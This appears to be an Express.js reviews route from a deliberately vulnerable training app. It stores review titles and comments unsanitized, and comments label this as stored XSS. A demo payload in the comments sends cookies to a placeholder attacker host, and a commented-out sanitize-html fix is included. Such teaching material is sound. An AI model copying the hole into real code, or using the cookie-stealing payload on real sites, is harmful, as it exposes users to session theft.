/**
 * Reviews Routes
 * [VULN] Stored XSS: User-supplied content stored and served without sanitization
 */

const express = require('express');
const router = express.Router();
const db = require('../database/db');
const { authenticateToken } = require('../middleware/auth');

/**
 * POST /api/reviews
 *
 * [VULN-04] STORED XSS: Review content stored raw, executed in admin panel
 *
 * Burp Demo:
 *   POST /api/reviews with body:
 *   {
 *     "product_id": 1,
 *     "rating": 5,
 *     "title": "Great product",
 *     "comment": "<script>document.location='http://attacker.com/steal?c='+document.cookie</script>"
 *   }
 *
 *   Then visit GET /api/admin/reviews -> script executes in browser
 */
router.post('/', authenticateToken, (req, res) => {
  const { product_id, rating, title, comment } = req.body;

  if (!product_id || !rating) {
    return res.status(400).json({ error: 'Product ID and rating are required' });
  }

  if (rating < 1 || rating > 5) {
    return res.status(400).json({ error: 'Rating must be between 1 and 5' });
  }

  try {
    const product = db.prepare('SELECT id FROM products WHERE id = ?').get(product_id);
    if (!product) return res.status(404).json({ error: 'Product not found' });

    // Check for existing review
    const existing = db.prepare('SELECT id FROM reviews WHERE user_id = ? AND product_id = ?').get(req.user.id, product_id);
    if (existing) return res.status(409).json({ error: 'You have already reviewed this product' });

    // =============================================
    // [VULN] STORED XSS: No sanitization of title or comment
    // SECURE: Use sanitize-html or DOMPurify before storing
    // import sanitizeHtml from 'sanitize-html';
    // const safeComment = sanitizeHtml(comment, { allowedTags: [] });
    // =============================================
    const result = db.prepare(`
      INSERT INTO reviews (user_id, product_id, rating, title, comment, is_approved)
      VALUES (?, ?, ?, ?, ?, 0)
    `).run(req.user.id, product_id, rating, title || null, comment || null);

    // Update product rating
    const { avg_rating, count } = db.prepare(`
      SELECT AVG(rating) as avg_rating, COUNT(*) as count
      FROM reviews WHERE product_id = ? AND is_approved = 1
    `).get(product_id);

    db.prepare('UPDATE products SET rating = ?, review_count = ? WHERE id = ?')
      .run(avg_rating || 0, count, product_id);

    res.status(201).json({
      message: 'Review submitted successfully. It will be visible after moderation.',
      review_id: result.lastInsertRowid
    });

  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

/**
 * GET /api/reviews/product/:id
 * Get approved reviews for a product
 */
router.get('/product/:id', (req, res) => {
  try {
    const reviews = db.prepare(`
      SELECT r.*, u.name as user_name, u.avatar as user_avatar
      FROM reviews r
      JOIN users u ON r.user_id = u.id
      WHERE r.product_id = ? AND r.is_approved = 1
      ORDER BY r.created_at DESC
    `).all(req.params.id);

    res.json(reviews);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

/**
 * DELETE /api/reviews/:id
 */
router.delete('/:id', authenticateToken, (req, res) => {
  try {
    const review = db.prepare('SELECT * FROM reviews WHERE id = ?').get(req.params.id);
    if (!review) return res.status(404).json({ error: 'Review not found' });

    // Only allow deletion by owner or admin
    if (review.user_id !== req.user.id && req.user.role !== 'admin') {
      return res.status(403).json({ error: 'Forbidden' });
    }

    db.prepare('DELETE FROM reviews WHERE id = ?').run(req.params.id);
    res.json({ message: 'Review deleted' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

module.exports = router;
